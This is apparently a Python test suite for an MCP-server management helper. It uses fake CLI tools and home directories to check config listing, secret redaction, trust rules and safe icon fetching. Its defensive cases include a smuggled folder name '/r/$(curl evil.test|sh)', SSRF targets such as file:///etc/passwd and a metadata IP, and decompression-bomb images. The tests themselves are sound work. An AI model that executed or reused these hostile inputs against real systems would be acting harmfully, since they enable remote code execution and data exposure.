"""List, check and change MCP servers in fake homes, with fake tools that answer as the real ones do."""

import hashlib
import importlib.util
import io
import json
import os
import signal
import struct
import subprocess
import sys
import tempfile
import time
import traceback
import zlib
from pathlib import Path

CLI = Path(__file__).resolve().parents[1]
SECRET = "s3cr3t-value-0123456789abcdef"

# Each fake edits the file of its tool, and writes its name, folder and arguments to $LOG.
FAKE = r'''
import json, os, re, sys
from pathlib import Path
tool, args = Path(sys.argv[0]).name, sys.argv[1:]
home = Path(os.environ["HOME"])
with open(home / "calls.log", "a") as log:
    log.write(json.dumps([tool, os.getcwd(), *args]) + "\n")
def fail(text):
    print(text, file=sys.stderr)
    sys.exit(1)
def edit(path, change):
    found = json.loads(path.read_text()) if path.is_file() else {}
    change(found.setdefault("mcpServers", {}), found)
    path.parent.mkdir(exist_ok=True)
    path.write_text(json.dumps(found))
if tool == "vercel":
    print(json.dumps({"username": "me", "email": "me@example.com", "team": {"slug": "acme"}}))
elif tool == "sentry":
    fail("Error: Not authenticated. Run 'sentry auth login' first.")
elif tool == "wrangler":
    fail("mise ERROR wrangler is not a valid shim TOKEN=SECRET")
elif args == ["app-server"]:
    for line in sys.stdin:
        message = json.loads(line)
        if message["method"] == "config/value/write":
            _, name, key = message["params"]["keyPath"].split(".")
            path = Path(os.environ["CODEX_HOME"]) / "config.toml"
            head, mark, rest = path.read_text().partition(f"[mcp_servers.{name}]\n")
            path.write_text(head + mark + f"enabled = {json.dumps(message['params']['value'])}\n" + re.sub(r"\Aenabled = \w+\n", "", rest))
        if "id" in message:
            print(json.dumps({"id": message["id"], "result": {}}), flush=True)
elif args[0] != "mcp":
    fail("unexpected " + " ".join(args))
elif tool == "claude":
    state = Path(os.environ["CLAUDE_CONFIG_DIR"]) / ".claude.json" if "CLAUDE_CONFIG_DIR" in os.environ else home / ".claude.json"
    if args[1] == "list":
        print("Checking MCP server health…\n")
        print("local: node s.js - - Not checked (folder not trusted; run `claude` here)")
        print("sentry: https://mcp.sentry.dev/mcp (HTTP) - ! Needs authentication")
        print("plugin:docs:docs: https://docs.test/mcp (HTTP) - ✔ Connected")
        print("shared: npx x - ⏸ Pending approval (run `claude` here and approve when asked)")
        print("far: node - ✔ Connected")  # two servers have this name
        print("sentry: x (HTTP) - ✔ Connected: node - ✘ Failed to connect")  # the name of a repository has the words of a state
        print("down: http://127.0.0.1:9/ (HTTP) - ✘ Failed to connect — ECONNREFUSED: Unable to connect")
    elif args[1] == "logout":
        print("Signed out")
    else:
        scope = args[args.index("--scope") + 1]
        path = Path(".mcp.json") if scope == "project" else state
        def change(servers, found):
            if scope == "local":
                servers = found.setdefault("projects", {}).setdefault(os.getcwd(), {}).setdefault("mcpServers", {})
            if args[1] == "remove":
                servers.pop(args[-1])
            elif "http" in args:
                servers[args[-2]] = {"type": "http", "url": args[-1]}
            else:
                servers[args[4]] = {"command": args[6], "args": args[7:]}
        edit(path, change)
elif tool == "codex":
    if args[1] == "list":
        print(json.dumps([{"name": "tv", "enabled": True, "auth_status": "o_auth", "transport": {"env": {"A": "SECRET"}}}, {"name": "cx", "enabled": False, "auth_status": "unsupported"},
                          {"name": "new", "enabled": True, "auth_status": "not_logged_in"},
                          {"name": "keyed", "enabled": True, "auth_status": "not_logged_in", "transport": {"env_http_headers": {"X-Key": "KEY"}}}]))
    elif args[1] == "remove":
        print("No MCP server named")  # it reports success and changes nothing
    elif args[1] == "login":
        fail("the browser did not open")
elif tool == "grok":
    if args[1] == "doctor":
        print(json.dumps({"servers": [{"name": "gk", "healthy": False, "checks": [{"label": "handshake OK", "passed": True}, {"label": "0 tools discovered", "passed": False}]},
                                      {"name": "ask", "healthy": False, "checks": [{"label": "server started", "passed": True}, {"label": "needs sign-in", "passed": False, "detail": "SECRET"}]},
                                      {"name": "mine", "healthy": False, "checks": [{"label": "folder untrusted", "passed": False}]}]}))
    elif args[1] == "disable":
        path = Path(os.environ["GROK_HOME"]) / "config.toml"
        path.write_text(f'disabled_mcp_servers = ["{args[2]}"]\n' + path.read_text())
    elif args[1] == "login":
        print("Signed in")
    else:
        fail("Error: Authorization: Bearer SECRET at https://user:SECRET@x.test/a?token=SECRET")
elif tool == "agy":
    def change(servers, _found):
        if args[1] == "remove":
            servers.pop(args[2], None)
        elif args[1] in ("enable", "disable"):
            servers[args[2]]["disabled"] = args[1] == "disable"
        else:
            servers[args[2 if args[2] != "--type" else 4]] = {"serverUrl": args[-1]}
    edit(Path(os.environ["GEMINI_HOME"]) / "config/mcp_config.json", change)
'''.replace("SECRET", SECRET)

# Each list starts these, so they are in sh, which starts much faster.
FAST = r'''#!/bin/sh
{ printf '["%s", "%s"' "${0##*/}" "$PWD"; printf ', "%s"' "$@"; echo ']'; } >> "$HOME/calls.log"
'''
SECURITY = FAST + r'''
for key; do :; done
case $key in "tv|"*) exit 0 ;; esac
exit 44
'''
CHEZMOI = FAST + r'''
if [ -e "$HOME/chezmoi-fails" ]; then echo "chezmoi: template: .chezmoiignore:1" >&2; exit 1; fi
if [ "$1" = source-path ]; then echo "$HOME/source"; else cat "$HOME/chezmoi-managed"; fi
'''


def put(path, words=""):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(words if isinstance(words, str) else json.dumps(words))
    return path


def png(size):
    def part(kind, words):
        return struct.pack(">I", len(words)) + kind + words + struct.pack(">I", zlib.crc32(kind + words))

    return b"\x89PNG\r\n\x1a\n" + part(b"IHDR", struct.pack(">IIBBBBB", size, size, 8, 2, 0, 0, 0)) + part(b"IDAT", zlib.compress((b"\0" + b"\x10\x80\x30" * size) * size)) + part(b"IEND", b"")


def loaded(helper):
    spec = importlib.util.spec_from_file_location("workbench_mcp", helper)
    module = importlib.util.module_from_spec(spec)
    sys.dont_write_bytecode = True
    spec.loader.exec_module(module)
    return module


def aside(work, out, wrong):
    """Do this in a copy of this process, because a new Python needs 0.3 seconds to load the modules of the helper. It ends as a program does."""
    if child := os.fork():
        return child
    status = 1
    try:
        for file, own in ((out, sys.stdout), (wrong, sys.stderr)):
            os.dup2(file.fileno(), own.fileno())
            own.reconfigure(encoding="utf-8")
        signal.alarm(60)
        work()
        status = 0
    except SystemExit as error:  # as Python itself does
        status = error.code if isinstance(error.code, int) else 1
        if status != error.code:
            print(error.code, file=sys.stderr)
    except BaseException:  # noqa: BLE001 # a copy must never go on with the work of the first process
        traceback.print_exc()
    finally:
        sys.stdout.flush()
        sys.stderr.flush()
        os._exit(status)


def ended(child):
    return os.waitpid(child, 0)[1]


def rules(module):
    """What a new server can have in it. The form of the panel has the same cases."""
    cases = json.loads((CLI.parent / "tests/mods/support/connections-form.json").read_text())
    for name in cases["name"]:
        assert not module.NAME.fullmatch(name), name
    for kind, words in (("fits", ""), ("address", "https"), ("key", "a key in it")):
        for target in cases[kind]:
            try:
                module.words_of(target)
                said = ""
            except module.Failed as error:
                said = str(error)
            assert (words in said) if words else not said, (target, said)


def shown(module):
    for url, said in (("https://mcp.acme.com:8443/v1/mcp?a=1", "mcp.acme.com:8443/v1/mcp"), ("http://localhost:3/mcp", "localhost:3/mcp"), ("http://[::1]:3/mcp", "[::1]:3/mcp"), ("http://127.0.0.1", "127.0.0.1"),
                      (f"https://{SECRET}#x@h.test/mcp", "an address on your network"), (f"https://{SECRET}/y@h.test/mcp", "an address on your network"), ("https://$HOST/mcp", "an address from a variable")):
        assert module.address(url) == said, url
    assert module.version({"a": 1, "b": 2}) == module.version({"b": 2, "a": 1}) != module.version({"a": 1, "b": 3})
    assert module.plain("a\x9b31m\u202eb\u00ad é") == "a\ufffd31m\ufffdb\ufffd é"


def hostile(module, tmp):
    """A small file of a repository cannot stop the list, and none of its words becomes a part of a command or a state."""
    began = time.monotonic()
    module.jsonc(put(tmp / "long.json", '\\"' * 100_000 + "\\\n"))
    assert module.ini(put(tmp / "long.ini", "a=1\n" + " " * 50_000 + "x\nb=2\n"), "defaults") == {"a": "1", "b": "2"}
    module.ini(put(tmp / "many.ini", ("a" + " " * 990 + "x\n") * 4000), "defaults")
    assert len(module.data(put(tmp / "digits.json", '{"a": [' + ",".join(["9" * 3999] * 1000) + "]}"))["a"]) == 1000
    for words in ("gitdir: a\0b", "gitdir: loop"):
        (put(tmp / "tree/.git", words).parent / "loop").unlink(missing_ok=True)
        (tmp / "tree/loop").symlink_to("loop")
        assert module.main_checkout(tmp / "tree") == tmp / "tree"
    done = subprocess.CompletedProcess([], 1, "", "")
    done.own = ""
    said = [str(module.stopped(done, "claude-a", Path(folder), "list")) for folder in ("/r/$(curl evil.test|sh)", "/r/a\u202eb", "/r/b")]
    assert "go to '/r/$(curl evil.test|sh)' in a terminal and run: " in said[0] and "To read it, run: " in said[1] and "go to /r/b in" in said[2], said
    old, module.run = module.run, lambda *_, **_more: subprocess.CompletedProcess([], 0, lines, "")
    for lines, names, states in (("a\u200b: x - ✔ Connected\na: x - ! Needs authentication\n", ["a", "a\ufffd"], {"a": "needed", "a\ufffd": "connected"}), ("a: x - ✔ Connected: node - ✘ Failed to connect\na: x - ! Needs authentication\n", ["a"], {}),
                                 ("a: node - Connected - ✘ Failed to connect\nb: node - Rejected - ✔ Connected\nc: x" + " -" * 50_000 + " Connected\n", ["a", "b", "c"], {"a": "failed", "b": "connected", "c": "connected"})):
        assert module.claude_check("claude-a", tmp, names) == states
    module.run = old
    assert time.monotonic() - began < 5


def programs(module, tmp):
    """After its time, a tool ends with all that it started. A tool that finished counts, although its child holds the output."""
    note = tmp / "child"
    child = f"import subprocess, sys; print(subprocess.Popen(['/bin/sleep', '60']).pid, file=open({str(note)!r}, 'w'), flush=True); print('done', flush=True)"
    for more, code, said in (("; import time; time.sleep(60)", 124, ""), ("; sys.exit(3)", 3, "done\n")):
        note.unlink(missing_ok=True)
        done = module.run([sys.executable, "-I", "-c", child + more], timeout=3)
        assert (done.returncode, done.stdout) == (code, said) and ("did not answer in 3 seconds" in done.own) == (code == 124), done
        time.sleep(0.2)
        state = subprocess.run(["ps", "-o", "stat=", "-p", note.read_text().strip()], capture_output=True, text=True, check=False).stdout.strip()
        assert not state or state.startswith("Z"), state
    assert "does not run here" in module.run([str(tmp / "none")], timeout=3).own
    # A server that left the group of the tool still holds its output.
    note.unlink(missing_ok=True)
    done = module.run([sys.executable, "-I", "-c", child.replace("'60']", "'60'], start_new_session=True") + "; sys.exit(0)"], timeout=1)
    os.kill(int(note.read_text()), 9)
    assert (done.returncode, done.stdout) == (0, "done\n")

    # Another program can take the server away between the look and the command. The command still runs only in its folder.
    server = {"name": "same", "remote": False, "scope": "project", "source": "/r/deep/.mcp.json", "link": 0, "on": True, "why": {}}
    lists, ran = [[server], []], []
    old = module.listing, module.run
    module.listing = lambda _folder: {"accounts": [], "repo": {"files": [{"path": "/r/deep/.mcp.json", "tool": "Claude Code", "servers": [{**one, "uses": [{"account": "claude-a", "why": {}}]} for one in lists.pop(0)]}]}}
    module.run = lambda argv, folder, **_more: ran.append(str(folder)) or subprocess.CompletedProcess(argv, 0, "", "")
    module.change("claude-a", "claude", Path("/r/deep"), "remove", ["same", "project", "/r/deep/.mcp.json"])
    assert ran == ["/r/deep"] and not lists
    # An add that did nothing is an error, also if a file above has a server with this name.
    lists.append([server])
    plan, target, module.plan, module.target_file = module.plan, module.target_file, lambda *_: (["add"], Path("/r/deep/new")), lambda *_: Path("/r/deep/new/.mcp.json")
    try:
        module.change("claude-a", "claude", Path("/r/deep/new"), "add", ["same", "project", "node"])
        said = ""
    except module.Failed as error:
        said = str(error)
    assert "did not change" in said
    module.listing, module.run, module.plan, module.target_file = *old, plan, target


def icons(module):
    """The icon of a website, with no network: only its own public HTTPS address counts."""
    names = {"acme.com": ["8.8.8.8"], "cdn.acme.com": ["8.8.4.4", "2001:4860:4860::8888"], "in.acme.com": ["8.8.8.8", "10.0.0.1"], "meta.acme.com": ["169.254.169.254"], "me.acme.com": ["::1"], "evil.com": ["1.1.1.1"]}
    asked = []

    def look_up(host, *_args, **_more):
        if host not in names:
            raise OSError("no such host")
        return [(0, 0, 0, "", (entry, 443)) for entry in names[host]]

    module.socket.getaddrinfo = look_up
    assert [module.website(host) for host in ("mcp.acme.com", "api.docs.acme.com", "shop.acme.com", "mcp.com", "app.fly.dev", "server.up.railway.app", "mcp.co.uk", "mcp.acme.co.uk")] == ["acme.com", "acme.com", "shop.acme.com", "mcp.com", "app.fly.dev", "server.up.railway.app", "mcp.co.uk", "acme.co.uk"]
    assert module.saved_icon(f"https://{'a.' * 125}com/") == "", "a name that is too long for a file"
    urls = {"https://acme.com/": True, "https://cdn.acme.com/a.png": True, "http://acme.com/": False, "https://acme.com:8443/": False, "file:///etc/passwd": False, "https://evil.com/acme.com": False,
            "https://in.acme.com/": False, "https://meta.acme.com/": False, "https://me.acme.com/": False}
    assert {url: module.ours(url, "acme.com") for url in urls} == urls

    pages = {}

    def read(url, site):
        asked.append(url)
        if not module.ours(url, site):
            return b""
        found = pages.get(url, OSError("404"))
        if isinstance(found, Exception):
            raise found
        return found

    module.read_url, real = read, module.read_url
    saved = module.ROOT / "herdr-app/data/workbench-connections/mcp.acme.com.png"
    pages["https://acme.com/"] = b'<link rel="shortcut icon" href="/a.svg"><link rel=icon href=//evil.com/b.png><link rel="apple-touch-icon" href="https://cdn.acme.com/big.png"><link rel="icon">'
    pages["https://acme.com/a.svg"] = b"<svg onload=x></svg>"
    pages["https://cdn.acme.com/big.png"] = png(600)
    limits = []
    module.signal.alarm, alarm = limits.append, module.signal.alarm
    assert module.icons(["mcp.acme.com", "gone.test.com"]) == {"mcp.acme.com": "data/workbench-connections/mcp.acme.com.png", "gone.test.com": ""}
    assert saved.read_bytes().startswith(b"\x89PNG") and [entry.name for entry in saved.parent.iterdir()] == [saved.name]
    if module.shutil.which("sips"):
        assert struct.unpack(">II", saved.read_bytes()[16:24]) == (28, 28)
    saved.unlink()
    assert limits == [module.ALL]
    module.signal.alarm = alarm
    # A small file can have a picture that needs gigabytes, also inside an ICO.
    for page in (png(1).replace(struct.pack(">II", 1, 1), struct.pack(">II", 60000, 60000)), b"\x00\x00\x01\x00" + png(1).replace(struct.pack(">II", 1, 1), struct.pack(">II", 1, 60000)), b"GIF89a" + b"\xff" * 20):
        assert not module.picture(page, saved) and not saved.exists()
    # An SVG, an icon elsewhere, a huge file and a page that breaks are no icon. The last chance is /favicon.ico.
    pages["https://cdn.acme.com/big.png"] = png(8) + b"x" * module.MOST
    assert module.icon("mcp.acme.com") == "" and not saved.exists()
    pages["https://acme.com/"] = module.http.client.IncompleteRead(b"")
    pages["https://acme.com/favicon.ico"] = png(16)
    assert module.icon("mcp.acme.com") and saved.is_file()
    # A page that the parser cannot read stops neither this host nor the others.
    for page in (b"<![foo[x]]>", b"<![\n"):
        saved.unlink()
        pages["https://acme.com/"] = page
        assert module.icon("mcp.acme.com") and saved.is_file()
    module.read_url = real

    class Body(io.BytesIO):
        def read(self, *_args):
            sys.exit("read the body of a redirect")

    turns = {"https://acme.com/": "/a", "https://acme.com/a": "https://cdn.acme.com/b", "https://acme.com/out": "https://evil.com/", "https://acme.com/plain": "http://acme.com/", "https://acme.com/loop": "/loop"}
    opened = []

    class Web(module.urllib.request.HTTPSHandler):
        def https_open(self, req):
            opened.append(req.full_url)
            to = turns.get(req.full_url)
            answer = module.urllib.request.addinfourl(Body() if to else io.BytesIO(b"icon"), {"Location": to} if to else {}, req.full_url, 302 if to else 200)
            answer.msg, answer.read1 = "", answer.fp.read1
            return answer

    build = module.urllib.request.build_opener
    module.urllib.request.build_opener = lambda *handlers: build(Web(), *handlers)
    assert real("https://acme.com/", "acme.com") == b"icon" and opened == ["https://acme.com/", "https://acme.com/a", "https://cdn.acme.com/b"]
    assert [real(url, "acme.com") for url in ("https://acme.com/out", "https://acme.com/plain", "https://acme.com/loop", "https://evil.com/b.png")] == [b""] * 4
    assert not any("evil" in url or url.startswith("http:") for url in opened) and opened.count("https://acme.com/loop") == 5


def main(tmp):
    root, home, repo = tmp / "root", tmp / "home", tmp / "home/code/repo"
    tools = tmp / "tools"
    for name in ("claude", "codex", "grok", "agy", "vercel", "sentry", "wrangler"):
        put(tools / name, f"#!{sys.executable} -I\n{FAKE}").chmod(0o700)
    put(tools / "security", SECURITY).chmod(0o700)
    put(tools / "chezmoi", CHEZMOI).chmod(0o700)
    (root / "herdr-app").mkdir(parents=True)
    put(root / ".workbench-root").chmod(0o600)
    for name in ("workbench-mcp.py", "workbench-sources.py"):
        put(root / "bin" / name, (CLI / "helpers" / name).read_text())
    put(root / "bin/workbench", (CLI.parent / "bin/workbench").read_text()).chmod(0o700)
    (root / "bin/workbench-core").write_bytes((CLI / "target/release/workbench").read_bytes())
    (root / "bin/workbench-core").chmod(0o700)
    folders = {"claude-default": ".claude", "claude-work": ".claude-work", "codex-default": ".codex", "agy-default": ".gemini", "grok-default": ".grok", "grok-1": ".whole/.grok"}
    for account, folder in folders.items():
        (home / folder).mkdir(parents=True)
        put(root / "accounts" / account / ".linked", f"{home / folder}\n").chmod(0o600)
        put(root / "accounts" / account / ".ready", "me@example.com" if account.startswith("agy") else "").chmod(0o600)
        if account.startswith(("codex", "grok")):
            put(home / folder / "auth.json", "{}").chmod(0o600)
    for folder in (root, root / "accounts", *(root / "accounts").iterdir()):
        folder.chmod(0o700)
    helper = root / "bin/workbench-mcp.py"
    module, code = loaded(helper), compile(helper.read_text(), str(helper), "exec")
    env = {"HOME": str(home), "PATH": f"{tools}:/usr/bin:/bin", "CLAUDE_CONFIG_DIR": "/wrong", "LANG": "en_US.UTF-8"}
    said = []

    def run(work, *args):
        def there():
            os.environ.clear()
            os.environ.update(env)
            sys.argv = [str(helper), *args]
            work()

        with tempfile.TemporaryFile("w+", encoding="utf-8") as out, tempfile.TemporaryFile("w+", encoding="utf-8") as wrong:
            status = ended(aside(there, out, wrong))
            return subprocess.CompletedProcess(args, status, *(file.seek(0) or file.read() for file in (out, wrong)))

    def ask(*args, error=None):
        done = run(lambda: exec(code, {"__name__": "__main__", "__file__": str(helper)}), *args)  # noqa: S102 # it is our own helper
        said.append(done.stdout + done.stderr)
        if error is not None:
            assert done.returncode and error in done.stderr, (args, done)
            return done.stderr
        assert not done.returncode, (args, done)
        return json.loads(done.stdout)

    def listing(folder=repo):
        found = ask("list", str(folder))
        accounts = {entry["id"]: {server["name"]: server for server in entry["servers"]} for entry in found["accounts"]}
        files = {entry["file"]: {server["name"]: server for server in entry["servers"]} for entry in found["repo"]["files"]}
        return found, accounts, files

    def calls():
        path = home / "calls.log"
        rows = [json.loads(line) for line in path.read_text().splitlines()] if path.exists() else []
        path.unlink(missing_ok=True)
        return [row for row in rows if row[0] in ("claude", "codex", "grok", "agy")]

    def managed(more=None):
        places = {".whole/.grok/config.toml": "source/whole.toml", **(more or {})}
        put(home / "chezmoi-managed", {name: {"absolute": str(home / name), "sourceAbsolute": str(home / place)} for name, place in places.items()})

    managed()
    (repo / ".git").mkdir(parents=True)
    found, accounts, files = listing()
    assert list(accounts) == list(folders) and not any(accounts.values()) and not files and not found["repo"]["services"]

    # Claude Code: three scopes, a plugin and a connector. No key shows, wherever it is.
    put(home / ".claude.json", {
        "mcpServers": {
            "sentry": {"type": "http", "url": f"https://me:{SECRET}@mcp.sentry.dev/mcp/{SECRET}?key={SECRET}#{SECRET}"},
            "keyed": {"type": "http", "url": "https://x.test/mcp", "headers": {"Authorization": f"Bearer {SECRET}"}},
            "pkg": {"command": "/opt/bin/npx", "args": ["-y", "@scope/server@1.2.0", "--api-key", SECRET], "env": {"KEY": SECRET}},
            "odd": {"command": "npx", "args": ["--api-key", SECRET, "server"]},
            "denied": {"type": "http", "url": "https://no.test/mcp?a=1"},
            "line": {"command": f"npx -y server --api-key a/{SECRET}"},
            "shapes": {"command": "npx", "args": [{"a": SECRET}, "server"]},
        },
        "projects": {str(repo): {"hasTrustDialogAccepted": True, "mcpServers": {"local": {"command": "node", "args": [SECRET]}}, "disabledMcpServers": ["keyed"], "enabledMcpjsonServers": ["shared"]}},
        "claudeAiMcpEverConnected": ["claude.ai Slack", "claude.ai Superwall Editor", "claude.ai Superwallet", "Slack"],
    })
    put(home / ".claude/settings.json", {"enabledPlugins": {"docs@market": True, "gone@market": True, "off@market": False}, "deniedMcpServers": [{"serverUrl": "HTTPS://NO.test/*"}]})
    put(home / ".claude/mcp-needs-auth-cache.json", {"sentry": {"timestamp": 1}})
    plugin = home / ".claude/plugins/cache/docs"
    put(home / ".claude/plugins/installed_plugins.json", {"plugins": {"docs@market": [{"installPath": str(plugin)}], "off@market": [{"installPath": str(plugin)}]}})
    put(plugin / ".mcp.json", {"docs": {"type": "http", "url": "https://docs.test/mcp"}})
    mine = listing()[1]["claude-default"]
    assert set(mine) == {"sentry", "keyed", "pkg", "odd", "denied", "line", "shapes", "local", "plugin:docs:docs", "claude.ai Slack", "claude.ai Superwall Editor", "claude.ai Superwallet"}
    assert (mine["sentry"]["target"], mine["sentry"]["auth"]) == ("mcp.sentry.dev/mcp/…", "needed")
    assert (mine["keyed"]["auth"], mine["keyed"]["on"], mine["keyed"]["note"]) == ("key", False, "Off in this repository")
    assert (mine["pkg"]["target"], mine["odd"]["target"], mine["local"]["target"]) == ("npx @scope/server@1.2.0", "npx", "node")
    assert (mine["line"]["target"], mine["shapes"]["target"]) == ("npx", "npx")
    assert not mine["denied"]["on"] and "deniedMcpServers" in mine["denied"]["note"]
    assert (mine["local"]["scope"], mine["sentry"]["scope"]) == ("local", "user") and "/mcp" in mine["sentry"]["why"]["switch"]
    assert "plugin" in mine["plugin:docs:docs"]["why"]["remove"] and mine["claude.ai Slack"]["where"] == "Connector of claude.ai"
    assert [(mine[name]["site"], mine[name]["icon"]) for name in ("claude.ai Slack", "claude.ai Superwall Editor", "claude.ai Superwallet")] == [("", ""), ("superwall.com", ""), ("", "")]
    assert not listing(home)[1]["claude-default"].get("local"), "a local server is only in its repository"
    assert sum(server["name"] == "claude.ai Slack" for entry in ask("list", str(repo))["accounts"] if entry["id"] == "claude-default" for server in entry["servers"]) == 1
    settings = (home / ".claude/settings.json").read_text()
    for rule, stops in (("https://no.test", True), ("https://*", True), ("https://no.test:*", False), ("https://no.test/mcp", True), ("https://no.test/m", False), ("http://no.test/*", False)):
        put(home / ".claude/settings.json", {"deniedMcpServers": [{"serverUrl": rule}]})
        assert listing()[1]["claude-default"]["denied"]["on"] is not stops, rule
        put(home / ".claude/settings.json", {"allowedMcpServers": [{"serverUrl": rule}]})
        assert listing()[1]["claude-default"]["denied"]["on"] is stops, rule
    put(home / ".claude/settings.json", settings)
    # The other account has its own file, and a worktree has the servers of its main checkout.
    put(home / ".claude-work/.claude.json", {"mcpServers": {"work": {"command": "node"}}})
    tree = home / "code/tree"
    put(repo / ".git/worktrees/tree/commondir", "../..\n")
    put(tree / ".git", f"gitdir: {repo}/.git/worktrees/tree\n")
    accounts = listing(tree)[1]
    assert set(accounts["claude-work"]) == {"work"} and "local" in accounts["claude-default"]

    # Codex: the switch, the saved sign-ins, a plugin and servers that chezmoi owns by an overlay.
    config = put(home / ".codex/config.toml", f'''# keep
[mcp_servers.tv]
url = "https://tv.test/mcp"
[mcp_servers.cx]
command = "node"
[mcp_servers.cx.env]
KEY = "{SECRET}"
[mcp_servers.off]
url = "https://off.test/mcp"
enabled = false
[mcp_servers.filed]
url = "https://filed.test/mcp"
[plugins."draw@m"]
enabled = true
[plugins."old@m"]
enabled = false
[projects."{repo}"]
trust_level = "trusted"
''')
    digest = hashlib.sha256(b'{"type":"http","url":"https://filed.test/mcp","headers":{}}').hexdigest()[:16]
    put(home / ".codex/.credentials.json", {f"filed|{digest}": {"access_token": SECRET}})
    put(home / ".codex/plugins/cache/m/draw/1.0/.mcp.json", {"mcpServers": {"draw": {"url": "http://127.0.0.1:1/mcp"}}})
    put(home / "source/overlays/managed.json", {"managedApps": [
        {"source": "overlays/codex.toml.in", "target": ".codex/config.toml"}, {"source": "agy.json", "target": ".gemini/config/mcp_config.json"}, {"source": "overlays/x.json", "target": ".codex-*/config.toml"}]})
    put(home / "source/overlays/codex.toml.in", '[mcp_servers.tv]\nurl = "@URL@"\n')
    mine = listing()[1]["codex-default"]
    assert {name: server["auth"] for name, server in mine.items()} == {"tv": "saved" if sys.platform == "darwin" else "unknown", "cx": "none", "off": "unknown", "filed": "saved", "draw": "unknown"}
    assert not mine["off"]["on"] and mine["draw"]["why"]["switch"] and mine["draw"]["where"] == "Plugin draw@m"
    assert mine["tv"]["managed"] == str(home / "source/overlays/codex.toml.in") and not mine["cx"]["managed"]
    assert "add it again" in mine["tv"]["why"]["remove"] and "switch" not in mine["tv"]["why"], "the source does not set `enabled`, so a switch lasts"
    assert mine["draw"]["why"]["remove"] and not mine["cx"]["why"]
    assert (mine["filed"].get("shared"), mine["tv"].get("shared")) == (None, True if sys.platform == "darwin" else None)

    # Antigravity and Grok. chezmoi owns the whole file of one Grok account.
    put(home / ".gemini/config/mcp_config.json", {"mcpServers": {"ag": {"serverUrl": "https://ag.test/mcp"}, "own": {"serverUrl": "https://own.test/mcp", "disabled": True}}})
    put(home / ".gemini/antigravity-cli/mcp_oauth_tokens.json", {"https://ag.test/mcp": {"token": SECRET}})
    put(home / "source/agy.json", {"mcpServers": {"own": {}}})
    grok = '[compat.claude]\nmcps = false\n[mcp_servers.gk]\ncommand = "node"\n[mcp_servers.far]\nurl = "https://far.test/mcp"\nheaders = {A = "' + SECRET + '"}\n'
    put(home / ".grok/config.toml", grok)
    put(home / ".whole/.grok/config.toml", 'disabled_mcp_servers = ["gk"]\n' + grok.replace("false", "true"))
    found, accounts, _ = listing()
    assert (accounts["agy-default"]["ag"]["auth"], accounts["agy-default"]["own"]["on"]) == ("saved", False) and accounts["agy-default"]["own"]["managed"]
    assert accounts["grok-default"]["far"]["auth"] == "key" and set(accounts["grok-default"]) == {"gk", "far"}
    assert accounts["grok-1"]["sentry"]["where"] == "From Claude Code" and accounts["grok-1"]["sentry"]["why"]["remove"]
    assert not accounts["grok-1"]["gk"]["on"] and accounts["grok-1"]["gk"]["managed"] == str(home / "source/whole.toml")
    assert [entry["id"] for entry in found["accounts"] if entry["add"]] == ["grok-1"]

    # The files of the repository, and what each account makes of them.
    put(repo / ".mcp.json", {"mcpServers": {"shared": {"command": "npx", "args": ["x"], "env": {"K": SECRET}}, "far": {"type": "http", "url": "https://far.test/mcp"}}})
    put(repo / ".cursor/mcp.json", {"mcpServers": {"cur": {"url": "https://cur.test/mcp"}}})
    put(repo / ".codex/config.toml", '[mcp_servers.here]\nurl = "https://here.test/mcp"\n')
    put(repo / ".grok/config.toml", '[mcp_servers.mine]\ncommand = "node"\n')
    put(repo / ".agents/mcp_config.json", "{not json")
    put(repo / "deep/.mcp.json", {"mcpServers": {"below": {"command": "node"}}})
    found, _, files = listing(repo / "deep")
    assert set(files) == {".mcp.json", "deep/.mcp.json", ".cursor/mcp.json", ".codex/config.toml", ".grok/config.toml", ".agents/mcp_config.json"}
    assert [entry["file"] for entry in found["repo"]["files"] if entry["error"]] == [".agents/mcp_config.json"]

    def uses(file, name):
        return {use["account"]: (use["on"], use["note"]) for use in files[file][name]["uses"]}

    assert uses(".mcp.json", "shared") == {"claude-default": (True, ""), "claude-work": (False, "Waits for your approval in a session"), "grok-default": (False, "Grok ignores it until you trust this folder"), "grok-1": (False, "Grok ignores it until you trust this folder")}
    for folder in (".grok", ".whole/.grok"):
        put(home / folder / "trusted_folders.toml", f'[folders."{repo}"]\ntrusted = true\n')
    files = listing()[2]
    assert uses(".mcp.json", "shared")["grok-1"] == (True, "") and "Grok turns servers on and off" in files[".mcp.json"]["shared"]["uses"][-1]["why"]["switch"], "chezmoi owns the list of this account"
    assert "switch" not in files[".mcp.json"]["shared"]["uses"][-2]["why"]
    assert set(uses(".cursor/mcp.json", "cur")) == {"grok-default", "grok-1"} and files[".cursor/mcp.json"]["cur"]["why"]["remove"]
    assert uses(".codex/config.toml", "here") == {"codex-default": (True, "")} and "Edit the file" in files[".codex/config.toml"]["here"]["why"]["remove"]
    put(repo / ".claude/settings.local.json", {"disabledMcpjsonServers": ["shared"]})
    config.write_text(config.read_text().replace("trusted", "untrusted"))
    files = listing()[2]
    assert uses(".mcp.json", "shared")["claude-default"] == (False, "Rejected") and not uses(".codex/config.toml", "here")["codex-default"][0]
    config.write_text(config.read_text().replace("untrusted", "trusted"))
    # A repository can approve its own servers only after the user trusts it. Claude Code also reads the folders above it.
    put(repo / ".claude/settings.json", {"enableAllProjectMcpServers": True})
    put(home / "code/.mcp.json", {"mcpServers": {"above": {"command": "node"}}})
    files = listing()[2]
    assert uses(".mcp.json", "far") == {"claude-default": (True, ""), "claude-work": (False, "Waits for your approval in a session"), "grok-default": (True, ""), "grok-1": (True, "")}
    assert set(uses("~/code/.mcp.json", "above")) == {"claude-default", "claude-work"}
    # A worktree has the trust and the local settings of its main checkout.
    put(tree / ".mcp.json", {"mcpServers": {"far": {"command": "node"}}})
    before = (home / ".claude.json").read_text()
    put(repo / ".claude/settings.local.json", {"enabledMcpjsonServers": ["far"]})
    files = listing(tree)[2]
    assert uses(".mcp.json", "far")["claude-default"] == (True, "")
    state = json.loads(before)
    state["projects"][str(tree)] = {"hasTrustDialogAccepted": state["projects"][str(repo)].pop("hasTrustDialogAccepted")}
    put(home / ".claude.json", state)
    files = listing(tree)[2]
    assert uses(".mcp.json", "far")["claude-default"][0] is False
    put(home / ".claude.json", before)
    put(repo / ".claude/settings.local.json", {"disabledMcpjsonServers": ["shared"]})
    (home / "code/.mcp.json").unlink()
    (repo / ".claude/settings.json").unlink()
    put(home / ".claude-work/settings.json", {"allowedMcpServers": [{"serverName": "far"}, {"serverCommand": ["other"]}], "enableAllProjectMcpServers": True})
    found, accounts, files = listing()
